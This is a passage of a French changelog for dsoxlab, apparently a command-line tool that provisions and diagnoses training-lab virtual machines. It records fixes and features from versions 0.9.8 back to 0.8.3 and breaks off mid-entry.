## [0.9.8] - 2026-11-16

### Corrigé

- **`infra status` ne prend plus une machine arrêtée pour un crash quand elle
  n'est pas censée démarrer avec l'hôte.** Pour tout domaine arrêté, il disait
  « le template le démarre au boot, il a donc été arrêté après coup (tueur de
  mémoire, crash qemu, arrêt manuel) ». C'était vrai avant la 0.9.5. Depuis, une
  machine ne démarre avec l'hôte que si `meta.yml` pose
  `infra.autostart: true` ; sans ce réglage, une machine arrêtée après un
  redémarrage de l'hôte est dans son état normal, et le message faisait
  chercher un crash qui n'avait pas eu lieu. Le message suit désormais
  `infra.autostart` : sans lui, il dit que la machine ne démarre pas avec l'hôte
  et donne la commande qui la démarre ; la piste du crash ne reste que quand la
  machine aurait dû démarrer.

## [0.9.7] - 2026-11-16

### Corrigé

- **Installer Docker ajoute votre compte au groupe `docker`, et un démon qui
  refuse reçoit une commande.** Sur Pop!_OS 24.04, `doctor --fix --clients`
  installait Docker puis jugeait sa propre étape en échec : le démon répondait
  « permission denied » à un compte hors du groupe `docker`, et le contrôle ne
  proposait qu'un lien, si bien que Docker disparaissait ensuite du diagnostic
  (ni installé, ni à installer). L'étape Docker finit désormais par
  `sudo usermod -aG docker $USER`, comme le demande la page de
  post-installation de Docker, et demande de se reconnecter. Un Docker déjà
  installé qui refuse le compte reçoit la même commande, ou seulement
  « déconnectez-vous puis reconnectez-vous » quand le compte est déjà dans le
  groupe.
- **Installer Incus fait de même : groupe `incus-admin`, puis
  `incus admin init --auto`.** Installé seul, Incus refusait le compte et
  n'avait aucun pool ; `--fix` jugeait alors sa propre étape en échec et
  s'arrêtait avant Docker. Un Incus qui refuse un compte déjà dans le groupe
  demande seulement de se reconnecter.
- Le message final de `--fix` ne nomme plus « les groupes kvm et libvirt »
  quel que soit le groupe ajouté, et `doctor` ne propose plus
  `dsoxlab doctor --fix` quand la seule étape restante est une étape que
  `--fix` ne lance pas (récupérer un catalogue).

Testé sur une VM Ubuntu 24.04 neuve, avec un compte dont le sudo exige un mot
de passe, un sudo tapé juste avant dans le même terminal, puis
`doctor --fix --clients` : une seule demande de mot de passe, Incus et Docker
installés et revérifiés ; après reconnexion, `docker ps` et `incus list`
répondent.

## [0.9.6] - 2026-11-16

### Corrigé

- **`doctor --fix` demande le mot de passe sudo quand sudo en exige un, même
  juste après un sudo tapé dans le même terminal.** Pour décider s'il passe
  `--ask-become-pass` à `ansible-playbook`, dsoxlab lançait `sudo -n true`, qui
  réussit aussi grâce au mot de passe que sudo garde quelques minutes. Le
  playbook partait alors sans rien demander, et le sudo lancé par Ansible, qui
  ne voit pas ce cache, échouait : « sudo: il est nécessaire de saisir un mot de
  passe » (signalé sur Pop!_OS 24.04). La sonde est désormais
  `sudo -n -k true` : `-k` ignore le mot de passe gardé en mémoire, et seul un
  vrai sudo sans mot de passe évite la question.
- **Les étapes facultatives se numérotent à la suite des étapes requises.**
  `doctor --fix --clients` affichait « 0. Installer Docker ».

## [0.9.5] - 2026-11-16

### Ajouté

- **Une invitation au premier `push`, affichée une fois par machine.** Après
  la première tentative qu'un `check` ou un `submit` enregistre, dans un
  terminal, sur un catalogue qui déclare un compte (`learning.sync`), dsoxlab
  dit comment retrouver le résultat dans Mon apprentissage sur le site :
  `dsoxlab login` (seulement quand aucune session de ce portail n'est
  enregistrée), `dsoxlab push`, `dsoxlab push --dry-run` pour voir d'abord ce
  qui serait envoyé, et « Aucun résultat n'est envoyé sans votre action ». Sur
  `submit`, elle vient après le lien de remise. Elle n'envoie rien, n'ouvre
  aucune connexion, ne rafraîchit aucun jeton, ne s'affiche jamais avec
  `--json` ni hors d'un terminal, et ne change ni le verdict ni le code de
  sortie. Un marqueur sous `XDG_STATE_HOME`
  (`dsoxlab/invitation-push-affichee`) l'empêche de revenir.

### Corrigé

- **`run` refuse une cible jamais montée, et nomme la commande qui la monte**
  (issue #380, blog-roadmap#186). Après un `provision` limité par `--host`, ou
  qui a laissé des machines éteintes faute de mémoire, `provision` affichait
  quand même l'adresse de chaque machine déclarée, et `run` envoyait Ansible
  vers l'adresse vide d'une machine commune que le lab vise : l'apprenant
  lisait une erreur SSH dans une tâche du lab (« UNREACHABLE … port 22 »).
  `run` s'arrête désormais avant tout playbook, en code 2 : « Ce lab vise
  ubuntu-lfcs-1.lab, qui ne tourne pas … Rien n'a été joué », suivi de
  `dsoxlab provision --host ubuntu-lfcs-1.lab`. Reproduit le 2026-11-16 sur
  une Ubuntu 24.04 préparée de zéro.

- **kvm provisionne de nouveau sur la famille RHEL 10 (AlmaLinux 10)**
  (issue #381). Là, `virsh domcapabilities` ne cite que le firmware Secure Boot
  (`OVMF_CODE.secboot.fd`), alors que `edk2-ovmf` installe aussi
  `/usr/share/edk2/ovmf/OVMF_CODE.fd` sans lui. dsoxlab ne lisait que cette
  liste : `provision` échouait sur « aucun firmware EFI utilisable » et
  conseillait d'installer un paquet déjà présent. Quand la liste ne contient
  aucun firmware sans Secure Boot, dsoxlab lit désormais les descripteurs de
  firmware QEMU (`/etc/qemu/firmware`, puis `/usr/share/qemu/firmware`), le
  format que libvirt lit lui-même, et retient le premier firmware UEFI x86_64
  q35 sans Secure Boot ni SMM, en mode `split` avec un modèle de NVRAM, dont le
  fichier existe. Mesuré sur AlmaLinux 10.2 : `provision` sort désormais en 0.

### Modifié

- **`dsoxlab doctor` guide jusqu'au bout : toutes les étapes qui manquent
  d'un coup, dans l'ordre, chaque commande prête à coller.** Deux machines
  vides mesurées le 2026-11-16 (Ubuntu 24.04 et AlmaLinux 10) obligeaient à
  relancer `doctor` après chaque geste pour découvrir le suivant, et
  `provision` échouait encore après un `doctor` vert. Le diagnostic :
  - affiche des **étapes numérotées** dans l'ordre des dépendances (git,
    provider, libvirt, groupes, pool, firmware EFI, Terraform, Ansible,
    collections, clé SSH du catalogue, Include de `~/.ssh/config`), chaque
    commande seule sur sa ligne au lieu d'être coupée dans une cellule de
    tableau, puis « À savoir », ce qui est prêt, et la commande unique
    `dsoxlab doctor --fix` ;
  - **ne cache plus aucun contrôle** : sans libvirt, le pool, les groupes et
    le firmware restent listés, « faire l'étape N d'abord » ; sans provider
    choisi, il diagnostique avec celui qu'il recommande (kvm sur un Linux qui
    expose `/dev/kvm`), sans l'enregistrer ;
  - **contrôle quatre choses de plus**, qui faisaient échouer `provision` ou
    `ssh` : la clé SSH du catalogue, la ligne `Include` de `~/.ssh/config`, le
    firmware EFI (issue #381), et les groupes `kvm`/`libvirt`, en distinguant
    « reconnectez-vous » de « rejoignez le groupe » ;
  - **donne des commandes, plus des liens**, lues dans une table par famille
    de distribution (`/etc/os-release`) : git, Terraform et Docker depuis leurs
    dépôts officiels, `systemctl enable --now libvirtd` au lieu de `start`, qui
    ne survivait pas au redémarrage, et plus de `dnf install incus` sur la
    famille RHEL, dont aucun dépôt de base ne l'a ;
  - avec `-v`, montre chaque contrôle et les mises en garde des lignes vertes
    (un Terraform plus ancien que la dernière version).
- **`doctor --fix` affiche son plan et demande d'abord.** Rien ne part sans
  `[y/N]` ou `--yes` ; sans terminal et sans `--yes`, rien ne part (code 1).
  Les étapes sans sudo sont lancées par dsoxlab ; celles avec sudo passent
  toutes par un seul `ansible-playbook --ask-become-pass -c local`, généré
  depuis la même table que l'affichage, qui demande le mot de passe une fois ;
  sans terminal, elles s'affichent à coller. Ansible est installé d'abord
  (`uv tool install ansible-core`). Chaque étape est revérifiée par un
  diagnostic refait, et **le premier échec arrête tout**, en nommant les
  étapes restantes : l'ancienne cascade continuait, et créait un pool sans
  libvirt. Docker et Incus, quand le catalogue n'en a pas besoin, ne viennent
  qu'avec `--clients`.
- **Une mémoire trop petite pour tout le catalogue ne bloque plus.** Elle
  passe sous « À savoir » avec `dsoxlab provision --host <machine>`, et dans
  `informational` en `--json` : `doctor --strict` ne sort plus en 9 pour elle.
  `start <lab>` reste bloquant sur la mémoire qu'exige son propre lab.
- `doctor --json` gagne trois champs par contrôle, sans rien retirer :
  `commands` (les lignes à coller), `after` (le contrôle à réparer d'abord) et
  `warning`. `fix` ne porte plus les commandes qui exigent un shell
  (Terraform, Docker) : lire `commands`. Les codes de sortie ne changent pas.
- La section d'installation de `docs/learner.fr.md` donne les mêmes commandes
  que le diagnostic, avec `sudo`, pour Debian/Ubuntu et la famille RHEL ; un
  test la tient mot pour mot alignée sur la table.

- **Les machines provisionnées ne démarrent plus avec l'hôte, sauf si le
  catalogue le demande** (issue #377). Les templates kvm et incus posaient le
  démarrage automatique sur chaque machine, sans moyen d'y échapper : au
  redémarrage d'un poste de formation, le 2026-11-16, les sept VM d'un
  catalogue sont remontées seules, dont cinq arrêtées exprès, et ont pris
  12 Go avant toute demande. La nouvelle clé `infra.autostart` du `meta.yml`
  (booléen, `false` par défaut) pilote `autostart` des domaines kvm et
  `boot.autostart` des instances incus. Seul le booléen YAML `true` l'active :
  une chaîne `"true"` le laisse coupé. Le réseau libvirt démarre toujours avec
  l'hôte : il ne coûte pas de mémoire, et sans lui une VM relancée à la main
  refuse un réseau inactif. Une stack déjà provisionnée prend la nouvelle
  valeur à son prochain `provision` : sur kvm, Terraform pose `autostart` à la
  création seulement (`lifecycle { ignore_changes }`) et dsoxlab l'aligne par
  `virsh autostart` après chaque apply, parce que `dmacvicar/libvirt` 0.9.7
  échoue sur cette mise à jour quand le domaine tourne (mesuré : « Provider
  produced inconsistent result », `.id` 8 -> 9). Un refus de `virsh` s'affiche,
  il n'est pas avalé. Sur incus, la mise à jour passe sans redémarrer
  l'instance (mesuré, même PID).

## [0.9.4] - 2026-11-15

### Ajouté

- **`dsoxlab new catalog` écrit les cinq badges du README de la collection.**
  Juste sous la ligne de langue de `README.md` et `README.fr.md` : CI, OpenSSF
  Scorecard, conformité Plumber, SLSA 3 et licence, dans la forme qu'emploient
  déjà les catalogues, avec les libellés Plumber et licence traduits en
  français. Le badge de licence suit la licence que pose le squelette
  (CC BY 4.0).
- **`new catalog --github <propriétaire>`** : le compte ou l'organisation GitHub
  du dépôt `<propriétaire>/<id>`. Il entre dans les badges et dans les commandes
  de vérification de `RELEASING.md`, `RELEASING.fr.md` et `attester.yml`. Sans
  lui, elles portent `<owner>`, et la commande dit de le remplacer. Un nom qui ne
  peut pas être un nom GitHub est refusé avant toute écriture.
- **Deux workflows de plus dans le squelette : `scorecard.yml` et
  `plumber.yml`**, repris du catalogue cloud avec leurs épinglages par SHA et
  leurs permissions minimales, plus le `.plumber.yaml` sans lequel l'action
  Plumber refuse de tourner. Sans eux, les badges Scorecard et Plumber restaient
  vides. Les deux se sautent tant que le dépôt est privé. `RELEASING` les décrit.

### Corrigé

- **Le `RELEASING` du squelette ne nomme plus un propriétaire GitHub réel.** Ses
  commandes `gh attestation verify`, `cosign verify-blob` et de ruleset visaient
  un compte fixe : un catalogue créé par quelqu'un d'autre aurait vérifié ses
  releases contre le dépôt d'un tiers. Elles prennent désormais le propriétaire
  de `--github`, ou `<owner>`.
- **Le ruleset proposé par le `RELEASING` du squelette exige exactement les
  contrôles que le squelette lance.** Repris d'un catalogue frère, il exigeait
  Zizmor, Actionlint, Poutine, CodeQL et d'autres, que le `ci.yml` du squelette
  ne lançait pas : appliqué tel quel, il bloquait toutes les pull requests. Le
  squelette lance désormais ces jobs (voir Ajouté), et un test confronte les
  contrôles exigés aux noms des jobs de `ci.yml`, dans les deux sens.
- **Une seule version de `harden-runner` dans le squelette** : `ci.yml`,
  `release.yml` et `attester.yml` passent en v2.22.3, l'épinglage des deux
  nouveaux workflows. Un test refuse une action épinglée sur deux versions.
- **Le squelette porte la chaîne de sécurité des catalogues frères**, reprise
  de `applications-ia-dsoxlab-training` (e7db2da), où tous les jobs sont verts.
  `ci.yml` gagne les jobs Zizmor, Actionlint, Poutine, Pre-commit parity et
  CodeQL (python et actions) à côté de `Contract, guardrails and lint`, et le
  ruleset de `RELEASING` exige ces sept contrôles sous leurs noms exacts. Un
  test développe la matrice CodeQL et vérifie l'accord dans les deux sens. Le
  squelette reçoit aussi `.github/dependabot.yml` (le modèle commun, `uv` et
  `github-actions`), `.github/codeql/config.yml` (fixtures et solutions
  exclues), `.github/CODEOWNERS` (le propriétaire de `--github`, ou `<owner>`),
  deux gabarits d'issue et `.poutine.yml`. `SECURITY.md` et `SECURITY.fr.md`
  suivent la référence : versions supportées, signalement privé par un avis de
  sécurité GitHub de `<owner>/<id>`, délais de divulgation, un périmètre écrit
  pour tout catalogue de labs, et ce que le dépôt ne demandera jamais.
  `setup-uv` passe en v10.3.3 dans tous les workflows : chaque action garde une
  seule version.

## [0.9.3] - 2026-11-14

### Ajouté

- **Un état brouillon pour un lab : `status: draft` dans `lab.yaml` (#369).**
  Optionnel, `published` par défaut : aucun catalogue existant ne change. Un lab
  brouillon est absent de `list-labs` (montré, marqué « brouillon », avec la
  nouvelle option `list-labs --drafts`), de `next` et de `start`, de `course`
  (sauf avec la nouvelle option `course <id> --drafts`) et de `progress`. Ses
  tentatives ne partent ni à l'export ni par `push`, et `export --lab <id>` le
  refuse. `run`, `check`, `submit` et `show` l'acceptent toujours par son
  identifiant, avec une ligne qui dit que c'est un brouillon.
  `validate-structure` le valide comme tout autre lab, et signale une valeur
  inconnue, qui se comporte comme `published`, comme pour `feedback`. `scores`
  ne change pas : c'est l'historique local de ce qui a été joué.
  `list-labs --json` et `show --json` portent `status` pour chaque lab, un champ
  ajouté sans rien casser. Documenté dans `docs/contract-v1`,
  `docs/machine-output` et `schemas/lab.schema.json`.
- **Un état brouillon pour un catalogue : `draft: true` au manifeste packagé.**
  `catalog list` et l'accueil ne proposent plus une telle entrée ;
  `catalog list --drafts` la montre, et `catalog add <url>` ou `<id>`
  l'installe toujours. `catalog list --json` porte `draft` pour chaque entrée
  connue. `certificats` repasse en brouillon tant qu'il ne publie aucun lab.

- **`doc_url` et `criteria[].lessons` se traduisent dans `lab.<lang>.yaml`.**
  Une leçon existe dans chaque langue du site, à une URL qui ne se déduit pas de
  l'autre, et un lab n'avait qu'un `doc_url` : `guide` envoyait un apprenant
  anglophone sur la page française. `lab.yaml` porte désormais les URL
  anglaises, comme il porte le `title` anglais, et `lab.fr.yaml` peut donner les
  françaises ; `guide`, `show` et `list-labs --json` rendent l'URL de la langue
  de la session, et une traduction qui ne les donne pas hérite des anglaises.
  `validate-structure` contrôle la forme de chaque URL qu'une traduction
  substitue, sans compter deux fois une URL héritée, et `--check-urls` interroge
  aussi les `doc_url` traduits. Aucun catalogue existant ne change : un
  `lab.yaml` qui garde son URL française se comporte comme avant.

### Corrigé

- **La documentation du moteur disait deux choses fausses.**
  `lab.<langue>.yaml` surcharge aussi le `label` de chaque critère, pas
  seulement `title` et `description` ; et dans `docs/machine-output`,
  `dsoxlab status` donne l'état d'un lab, quand la joignabilité des hôtes est
  `dsoxlab infra status`.

- **`scripts/gen-catalogues.py` refuse une entrée du manifeste qui ne publie
  aucun lab, sauf si elle est en brouillon.** La 0.9.2 mesurait `certificats` à
  zéro lab, l'écartait de la table du README, et laissait `catalog list` le
  proposer quand même aux apprenants. Une telle entrée est désormais un écart
  (sortie en 1), avec un message qui dit de la passer en `draft: true` ou de la
  retirer. Une entrée en brouillon est mesurée, reste hors de la table même avec
  des labs, et n'est jamais signalée, pas même comme dépôt public oublié.

### Modifié

- **`dsoxlab new catalog` renvoie à la documentation du moteur au lieu de la
  recopier** (#201). Le README qu'il écrivait portait une copie du contrat et
  du cycle de vie d'un lab, figée le jour du `new catalog` ; un inventaire du
  2026-11-14 a trouvé 50 fichiers faux dans 21 catalogues, nés pour la plupart
  de ce squelette. La section devient « Le moteur, documenté là où il vit »,
  avec des liens vers `contract-v1`, `commands`, `learner` et
  `catalog-author`. Le workflow CI généré ne dit plus que `validate-structure`
  ne voit que ce qui a chargé, faux depuis la 0.1.97.
- **`validate-structure` signale la documentation du moteur qu'un catalogue a
  recopiée et qui est devenue fausse** (nouvelle famille `stale_doc`, #201). Il
  cherche des phrases connues pour être fausses dans les Markdown versionnés
  hors de `labs/` et de `solution/`, CHANGELOG exclus : `list-labs` à lancer
  avant `validate-structure` (faux depuis la 0.1.97), `dsoxlab status` comme
  test de joignabilité des hôtes (c'est `dsoxlab infra status`), `runtime.host`
  (jamais lu), des fixtures copiées à plat (faux depuis la 0.1.37). Mesuré sur
  les catalogues le 2026-11-14 : 38 fichiers dans 18 catalogues, aucun faux
  positif. `validate-structure --json` gagne le compte `stale_doc`, une clé
  ajoutée sans rien casser.

### Documentation

- **Les décisions durables vivent désormais dans `docs/decisions/`, une fiche
  par décision** (#203). Plusieurs modules portaient un raisonnement
  d'architecture dans leurs commentaires : pourquoi un `flock` et pourquoi son
  fichier n'est jamais supprimé, pourquoi `ansible-core` est déclaré malgré ses
  100 Mo, pourquoi les paquets du premier démarrage ne bloquent pas. Ce
  raisonnement était juste, mais mal rangé : il allongeait les fichiers, et ne
  se retrouvait pas quand on cherchait « pourquoi ce choix ? ». Quatorze
  fiches, chacune en anglais et en français, de même forme courte : contexte,
  décision, conséquences, ce qui l'inverserait, statut et date. Les huit
  décisions listées dans l'issue sont rejointes par six prises depuis : le
  renversement des fixtures, l'état `degraded` d'un lab sans son moteur, les
  trois issues d'un contrôle, l'index stable des hôtes optionnels, le refus des
  hôtes hors contrat, et la table des catalogues mesurée sur les dépôts
  publiés. Le raisonnement a été déplacé, pas résumé : chaque mesure garde sa
  date.
- **Le code garde une ligne et un renvoi.** `locking.py`, `pyproject.toml`, les
  deux README des templates, `test_journal_en_anglais.py`,
  `infra/terraform.py`, `scripts/gen-catalogues.py` et quelques docstrings
  disent désormais l'essentiel en une ligne et renvoient à leur fiche. Les
  commentaires qui expliquent une seule ligne restent où ils sont. Aucun
  comportement ne change.
- **`tests/test_decisions.py` tient le répertoire** : chaque fiche a ses
  sections et sa jumelle dans l'autre langue, l'index cite chaque fiche, et
  chaque renvoi `docs/decisions/…` écrit dans le dépôt mène à un fichier qui
  existe. Il est montré capable de refuser un renvoi cassé.
- `docs/README.md` et `docs/design-principles.md` (et leurs versions
  françaises) renvoient au nouveau répertoire : les invariants disent ce qui
  est vrai, les décisions disent pourquoi on l'a choisi.

## [0.9.2] - 2026-11-14

### Corrigé

- **`dsoxlab catalog list` propose tous les catalogues publics, et le README
  compte leurs labs au lieu de réciter un chiffre écrit à la main.** Le README
  annonçait 414 labs dans 12 catalogues, dont 64 pour Kubernetes ; les dépôts
  publiés portaient 699 labs dans 18 catalogues, dont 111 pour Kubernetes. Sept
  catalogues publics manquaient au manifeste packagé, si bien que `catalog list`
  ne les proposait jamais : publier-service, proxmox, gitlab-ci, bdd,
  certificats, artefacts et mlops. Les chiffres étaient tapés dans
  `templates/catalogues.yml`, et le seul contrôle les comparait au disque local,
  et seulement quand le manifeste lui-même changeait.
- **Le manifeste ne porte plus aucun chiffre.** `scripts/gen-catalogues.py`
  compte les `labs/**/lab.yaml` de la branche par défaut de chaque dépôt PUBLIÉ,
  par l'API GitHub, celui qu'un apprenant clone, et réécrit la table du README.
  Il refuse un dépôt privé ou archivé inscrit au manifeste, et nomme tout dépôt
  public des mêmes propriétaires qui porte des labs sans y être inscrit. Sans
  réseau, ou sur un arbre tronqué, il sort en 2 au lieu de conclure. Un
  catalogue qui ne publie encore aucun lab (certificats, mesuré ce jour) reste
  au manifeste et hors de la table.
- **Le hook de pre-push le joue à chaque push**, et pas seulement quand le
  manifeste change, puisque ce sont les catalogues qui bougent ; la CI joue le
  même hook avec le jeton du job, qui ne sert qu'à lever la limite d'appels
  anonymes.

## [0.9.1] - 2026-11-14

Les bugs ouverts soldés, dont le plus grave était une perte silencieuse de VM.

### Corrigé

- **`provision` ne détruit plus les machines que ce `meta.yml` ne déclare pas**
  (#357). Deux checkouts d'un même dépôt (deux clones, deux worktrees git)
  partagent le même state Terraform, nommé par `repo.id`. Celui qui déclarait
  le moins d'hôtes détruisait les machines de l'autre à son premier
  `provision`, sans un mot. `provision` (avec ou sans `--host`) et
  `destroy --optional-hosts` nomment désormais chaque machine du state qui
  n'est ni un hôte commun ni un hôte optionnel de ce `meta.yml`, et refusent
  avec le nouveau code de sortie **12** (`HOTES_HORS_CONTRAT`).
  `provision --prune` les détruit volontairement, en les nommant. `destroy`
  les nomme avant la question, même avec `--yes`.

  Le refus a été préféré aux deux autres voies. Les garder en silence dans
  `var.hosts` est impossible : ce `meta.yml` ignore leur taille et leur
  distribution. Les détruire après un avertissement perd quand même une VM
  qu'une autre session utilise peut-être en plein lab. Un refus coûte une
  commande ; une VM perdue coûte le travail de l'autre. Le refus vaut même
  avec `--host`, qui ne les détruirait pas : le `provision` suivant sans
  `--host` le ferait, donc mieux vaut le dire au premier contact.

- **`run`, `reset` et `clean` nomment le geste quand aucun provider n'est
  résolu** (#319). Sur un lab `vm` dont `infra.provider` est une liste, sans
  provider actif, ils affichaient une trace Python complète
  (`ProviderUnresolved`). Ils affichent maintenant le même message que
  `provision`, avec `dsoxlab use --provider …`, et sortent en 1, avant tout
  verrou ou playbook.

- **`validate-structure` nomme chaque défaut** (#335). Les `doc_url` contrôlées
  par `--check-urls` n'étaient jamais affichées : leur rubrique manquait à la
  table d'affichage, et la commande sortait en 1 sur sa seule conclusion.
  Chaque défaut a maintenant sa ligne (lab, fichier, champ, message, et l'URL
  quand le message ne la porte pas), imprimée sans repli pour que les journaux
  de CI ne coupent pas l'URL. La conclusion donne le décompte : « 2 lab(s) sur
  63 ont… ». `--json` ne change pas.

- **`list-labs` : une aide sans nom de domaine, `--all`, et un vide qui
  s'explique** (#308). L'aide de `--section`, `--level` et `--bloc` citait des
  valeurs d'un seul catalogue (« linux, ansible… », « l1, lfcs… », « 1-8 ») ;
  elle dit maintenant d'où vient la valeur. `--all` / `-a` ignore le contexte
  actif le temps d'un listage, sans le modifier. Un résultat vide dû au cumul
  du contexte et des filtres le dit, avec le nombre de labs qui satisfont les
  filtres sans le contexte.

- **Incus : un hôte sans `role` ne fait plus échouer chaque `provision`.** Le
  template posait `user.lab.role` même vide ; Incus efface une clé de config
  vide, si bien que le provider échouait sur « Provider produced inconsistent
  result after apply: element "user.lab.role" has vanished » et laissait
  l'instance marquée à recréer, détruite et refaite à chaque `provision`
  suivant. La clé n'est plus posée que si le rôle a une valeur. `role` est
  optionnel dans le contrat : tout catalogue, et tout hôte optionnel de la
  0.9.0, déclaré sans lui était touché sur Incus ; aucun des catalogues
  mesurés le 2026-11-14 n'avait un tel hôte. Trouvé par le premier essai réel
  des hôtes optionnels sur Incus.

- **La documentation d'auteur dit ce que fait le moteur.** Quatre écarts
  relevés en écrivant le volet auteur de la formation DSOXLab : `new catalog`
  était dit n'écrire aucun `conftest.py` et, dans son aide, quatre éléments,
  alors qu'il pose un socle complet (conftest, workflows de CI et de release,
  pre-commit, gouvernance, ses propres tests) ; le `CONTRIBUTING` généré disait
  encore de lancer `list-labs` avant `validate-structure`, conseil caduc depuis
  la 0.1.97 ; `learning.sync`, que lisent `login` et `push`, n'était documenté
  que dans le schéma JSON, et le contrat affirmait encore que dsoxlab n'envoie
  « jamais » rien ; le guide d'auteur ne disait pas que le `conftest.py` généré
  n'importe rien de dsoxlab, à dessein, si bien qu'un catalogue `vm` ajoute
  lui-même `build_inventory`. Un test tient désormais chacun d'eux.

### Modifié

- **`services/doctor.py` est découpé en un paquet de familles de contrôles**
  (#199) : `services/doctor_controles/` porte le modèle, l'outillage, KVM, les
  pools libvirt, Incus, les ressources, le réseau, le catalogue et les
  conteneurs, aucun module au-delà de 271 lignes. `services/doctor.py` (1710
  lignes avant, 396 aujourd'hui) reste le point d'entrée : il réexporte chaque
  nom et garde le classement requis/informatif et `collect_checks`. Aucun
  changement de comportement : mêmes sorties, mêmes codes de sortie (9, 10),
  et la suite de tests existante passe sans qu'un seul test soit modifié.

### Inchangé

- **#358** (`start` et `doctor` comptaient tout le catalogue) était déjà
  corrigée en 0.8.2 ; rien ne restait dans le code. Deux tests couvrent
  désormais son croisement avec les hôtes optionnels de la 0.9.0 : `start`
  d'un lab qui cite un hôte optionnel par un rôle le passe au
  provisionnement, et `reset` ne retire jamais un hôte optionnel. Le point
  « mesurer ce que `destroy --host` fait d'une image de base partagée »
  demande une infrastructure réelle et reste ouvert.

### Mesuré

- **Les hôtes optionnels sur Incus 7.2**, le 2026-11-14, avec cette branche et
  un catalogue d'essai d'un hôte commun et de deux hôtes optionnels, tous sans
  `role` : `provision` n'a monté que l'hôte commun (`.11`) ; le `run` d'un lab
  qui cite le second hôte optionnel l'a monté en `.13` (index 2) et y a joué le
  socle ; un second `provision` est sorti en 0 avec un plan Terraform sans
  changement et les mêmes uuid d'instance ; `clean` a gardé l'hôte optionnel ;
  `destroy --optional-hosts` l'a retiré seul, l'hôte commun gardant sa date de
  création, son socle et le fragment SSH. Avant le correctif Incus de cette
  version, le même essai échouait dès le premier `provision`.
- **Un catalogue provisionné avant la 0.9.0 ne voit aucune adresse bouger** :
  sur le catalogue Kubernetes, trois machines KVM en marche, un
  `terraform plan` sur une copie de son state, avec les templates de la 0.9.0
  et les variables qu'elle génère, n'a montré aucun changement (index 0, 1, 2
  égaux aux anciens rangs). La PR de la 0.9.0 n'avait couvert ce point que par
  des tests unitaires.

## [0.9.0] - 2026-11-14

Des hôtes dont seuls quelques labs ont besoin, sans les faire tourner chez tous
les apprenants.

### Ajouté

- **`infra.optional_hosts` dans le `meta.yml`** (#365). Mêmes champs
  qu'`infra.hosts`, déclarés une fois. Un lab s'en sert en le citant, comme
  n'importe quel hôte, dans `runtime.targets[].host` ou `roles` : rien de
  nouveau dans le `lab.yaml`. Le besoin d'origine : deux labs de haute
  disponibilité du catalogue Kubernetes demandent deux plans de contrôle et un
  répartiteur de charge de plus, environ 5,6 Go. Ajoutés à `hosts`, ils
  auraient fait dépasser 16 Go à tous les apprenants de ce catalogue, pour deux
  labs.

  | Moment | Ce que devient un hôte optionnel |
  | --- | --- |
  | `provision` sans `--host` | pas monté ; s'il tourne déjà, il est gardé |
  | `run` ou `start` d'un lab qui le cite | monté s'il ne répond pas, puis le socle du catalogue y est joué |
  | `clean`, `reset` | gardé : reconstruire plusieurs machines à chaque essai coûte des minutes |
  | `destroy --optional-hosts` | retiré, et lui seul |
  | `destroy` | retiré avec tout le reste |
  | `doctor` seul | pas compté dans la mémoire du catalogue |

- **`dsoxlab destroy --optional-hosts`** retire les hôtes optionnels montés par
  des labs, et rien d'autre : les hôtes communs, leur socle et le fragment SSH
  qui les joint restent. L'option ne se combine pas avec `--host`.

- **`validate-structure` refuse un nom d'hôte déclaré deux fois**
  (`hote_en_double`) entre `infra.hosts` et `infra.optional_hosts` : les deux
  alimentent le même `for_each` Terraform, et un doublon faisait échouer le
  premier `provision` sur un message qui ne nommait pas le `meta.yml`.

### Modifié

- **L'adresse d'un hôte dérive d'un index explicite, et non de son rang dans
  `var.hosts`.** Les trois templates packagés (kvm, incus, outscale) lisent
  `hosts[].index`, la position de l'hôte dans la liste complète du `meta.yml`,
  hôtes communs d'abord. Sans lui, monter un hôte optionnel sans son voisin
  déplacerait une adresse d'un provisionnement au suivant, et le provider
  libvirt échoue sur toute mise à jour en place d'un domaine en marche. Pour un
  catalogue sans hôte optionnel, l'index vaut l'ancien rang : aucune adresse ne
  bouge.

- **Le socle du catalogue se rejoue pour un hôte qui ne l'a jamais reçu**, même
  à playbook inchangé. Le marqueur retient désormais les hôtes servis, et un
  `provision --host` complète cette liste au lieu de la remplacer. Un hôte
  retiré par `destroy --optional-hosts` en sort, pour recevoir le socle à
  nouveau quand il revient.

- **`destroy --host` résout ses hôtes comme `provision --host`**, par la même
  fonction : mêmes messages, mêmes codes de sortie.

### Mesuré

Sur un hyperviseur libvirt 10 réel, avec un catalogue d'essai d'un hôte commun
et de deux hôtes optionnels, le 2026-11-14 : `provision` n'a monté que l'hôte
commun ; le `run` d'un lab qui cite le second hôte optionnel l'a monté en `.13`
(sa position), et non en `.12` (son rang parmi les hôtes montés), puis y a joué
le socle avant `setup.yaml` ; un second `provision` a laissé un plan Terraform
sans changement et les deux identifiants de domaine libvirt intacts ; `clean` a
gardé l'hôte optionnel ; `destroy --optional-hosts` l'a retiré seul, a laissé
l'hôte commun en marche avec le même identifiant de domaine et son socle, a
réécrit le fragment SSH, et le plan Terraform suivant était vide.

## [0.8.3] - 2026-11-10

Un défaut du contrôle de release, et une rectification de la 0.8.2.

### Corrigé

- **`scripts/check-release.py` ne conclut plus « CI verte » sur zéro run**
  (#359). Une liste JSON vide s'écrit `"[]"`, donc non vide : aucune des
  branches « état inconnu » ne s'ouvrait, et le script tombait dans le `else`
  du vert. Mesuré juste avant le tag `v0.8.2` : lancé depuis une branche non
  fusionnée, où la CI ne tourne jamais, il annonçait « CI verte sur ce commit »
  sur un commit que rien n'avait construit. C'est la faute que ce dépôt refuse
  ailleurs : `doctor` a un code de sortie à lui, `10`, pour « n'a pas pu être
  mesuré ». Ici le verdict décide d'un tag, et une version publiée sur PyPI ne
  se reprend pas.

  Le message nomme la cause et le geste : la CI ne tourne que sur `main` et sur
  les pull requests, donc il faut fusionner d'abord. Il rappelle aussi que
  `gh run list --commit <sha>` exige le SHA **complet** : avec un SHA court il
  rend `[]` sans erreur.

- **Le décompte annoncé dans l'entrée 0.8.2 était faux, et il est rectifié
  dans cette entrée** (#359). Elle annonçait « 61 de ses 66 labs ne visent
  qu'un seul hôte » et « les cinq qui ont besoin du worker le déclarent tous par
  un `roles` ». Compté cible par cible, c'est **59** labs sur un hôte et **7**
  sur deux, et ces sept ne déclaraient **pas** le worker. Le décompte traitait
  les `targets` alternatives, que l'apprenant choisit par `--target`, comme des
  hôtes requis simultanément ; seul `roles` déclare un besoin cumulé.

  Ces sept labs ont échoué avec la 0.8.2 sur
  `ssh: connect to host 10.10.50.12: No route to host`, mesuré en VM : jusqu'à
  la 0.8.1, `provision` montait tout le catalogue et le défaut de déclaration
